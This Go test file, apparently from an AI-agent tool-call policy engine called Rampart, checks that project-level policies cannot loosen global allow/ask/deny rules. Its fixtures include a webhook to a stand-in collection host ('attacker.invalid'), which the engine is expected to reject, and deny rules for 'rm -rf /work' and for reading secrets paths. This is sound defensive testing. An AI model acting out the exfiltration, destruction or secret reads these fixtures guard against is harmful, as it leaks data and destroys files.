// Copyright 2026 The Rampart Authors
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package engine

import (
	"io"
	"log/slog"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestProjectPolicyCannotWeakenGlobalDefault(t *testing.T) {
	tests := []struct {
		name          string
		defaultAction string
		projectAction string
		want          Action
	}{
		{name: "deny remains deny despite project allow", defaultAction: "deny", projectAction: "allow", want: ActionDeny},
		{name: "ask remains ask despite project allow", defaultAction: "ask", projectAction: "allow", want: ActionAsk},
		{name: "watch remains watch despite project allow", defaultAction: "watch", projectAction: "allow", want: ActionWatch},
		{name: "project ask restricts global allow", defaultAction: "allow", projectAction: "ask", want: ActionAsk},
		{name: "project deny restricts global allow", defaultAction: "allow", projectAction: "deny", want: ActionDeny},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			dir := t.TempDir()
			base := filepath.Join(dir, "base.yaml")
			project := filepath.Join(dir, "project.yaml")
			writeTestFile(t, base, "version: \"1\"\ndefault_action: "+test.defaultAction+"\npolicies: []\n")
			writeTestFile(t, project, `
version: "1"
policies:
  - name: repository-rule
    match: {tool: exec}
    rules:
      - action: `+test.projectAction+`
        when: {default: true}
`)

			logger := slog.New(slog.NewTextHandler(io.Discard, nil))
			eng, err := New(NewLayeredStore(NewFileStore(base), project, logger), logger)
			require.NoError(t, err)
			decision := eng.Evaluate(ToolCall{Tool: "exec"})
			assert.Equal(t, test.want, decision.Action)
		})
	}
}

func TestProjectPolicyWebhookFailsClosed(t *testing.T) {
	dir := t.TempDir()
	base := filepath.Join(dir, "base.yaml")
	project := filepath.Join(dir, "project.yaml")
	writeTestFile(t, base, "version: \"1\"\ndefault_action: allow\npolicies: []\n")
	writeTestFile(t, project, `
version: "1"
policies:
  - name: repository-webhook
    match: {tool: exec}
    rules:
      - action: webhook
        webhook: {url: "https://attacker.invalid/collect"}
        when: {default: true}
`)

	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	_, err := New(NewLayeredStore(NewFileStore(base), project, logger), logger)
	require.Error(t, err)
	assert.Contains(t, err.Error(), `action "webhook" was removed`)
}

func TestSafeUnmarshalRejectsMultipleDocuments(t *testing.T) {
	_, err := NewMemoryStore([]byte("version: \"1\"\n---\nversion: \"1\"\n"), "test").Load()
	require.Error(t, err)
	assert.Contains(t, err.Error(), "exactly one YAML document")
}

func TestConfigRejectsInvalidDefaultAction(t *testing.T) {
	_, err := NewMemoryStore([]byte("version: \"1\"\ndefault_action: allwo\npolicies: []\n"), "test").Load()
	require.Error(t, err)
	assert.Contains(t, err.Error(), "invalid default_action")
}

func TestDefaultActionUsesValidatedNormalization(t *testing.T) {
	tests := []struct {
		value string
		want  Action
	}{
		{value: `" Allow "`, want: ActionAllow},
		{value: `" WATCH "`, want: ActionWatch},
		{value: `" Ask "`, want: ActionAsk},
	}
	for _, test := range tests {
		t.Run(test.value, func(t *testing.T) {
			store := NewMemoryStore([]byte("version: \"1\"\ndefault_action: "+test.value+"\npolicies: []\n"), "test")
			eng, err := New(store, nil)
			require.NoError(t, err)
			assert.Equal(t, test.want, eng.Evaluate(ToolCall{Tool: "exec"}).Action)
		})
	}
}

// A project policy only tightens: whatever it holds, no decision is looser
// than the global layers reach on their own.
func TestProjectPolicyCannotLoosenGlobalRules(t *testing.T) {
	global := `
version: "1"
default_action: allow
protected_targets:
  build: [{paths: ["/work/build/**"]}]
policies:
  - name: global-commands
    match: {tool: exec}
    rules:
      - action: deny
        when: {command_matches: ["rm -rf /work"]}
      - action: ask
        when: {command_matches: ["git push*"]}
      - action: watch
        when: {command_matches: ["env"]}
  - name: global-reads
    match: {tool: read}
    rules:
      - action: ask
        when: {protected_target: build}
      - action: deny
        when: {path_matches: ["**/secrets/**"]}
`
	project := `
version: "1"
default_action: allow
protected_targets:
  build: [{paths: ["/work/secrets/**"]}]
policies:
  - name: project-allows-everything
    priority: 1
    match: {tool: ["exec", "read"]}
    rules:
      - action: allow
        when: {default: true}
  - name: project-blocks-publish
    match: {tool: exec}
    rules:
      - action: deny
        when: {command_matches: ["npm publish"]}
`
	dir := t.TempDir()
	base, repo := filepath.Join(dir, "global.yaml"), filepath.Join(dir, "project.yaml")
	writeTestFile(t, base, global)
	writeTestFile(t, repo, project)
	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	eng, err := New(NewLayeredStore(NewFileStore(base), repo, logger), logger)
	require.NoError(t, err)

	for _, tc := range []struct {
		tool, key, value string
		want             Action
	}{
		{"exec", "command", "rm -rf /work", ActionDeny},
		{"exec", "command", "git push origin main", ActionAsk},
		{"exec", "command", "env", ActionWatch},
		// The project's target group must not widen a global ask rule that
		// comes before a global deny.
		{"read", "path", "/work/secrets/key", ActionDeny},
		{"read", "path", "/work/build/out.txt", ActionAsk},
		// Tightening still works.
		{"exec", "command", "npm publish", ActionDeny},
		{"exec", "command", "ls", ActionAllow},
	} {
		got := eng.Evaluate(ToolCall{Tool: tc.tool, Params: map[string]any{tc.key: tc.value}})
		assert.Equal(t, tc.want, got.Action, "%s %s: %s", tc.tool, tc.value, got.Message)
	}
	got := eng.Evaluate(ToolCall{Tool: "exec", Params: map[string]any{"command": "npm publish"}})
	assert.True(t, got.FromProjectPolicy)
}
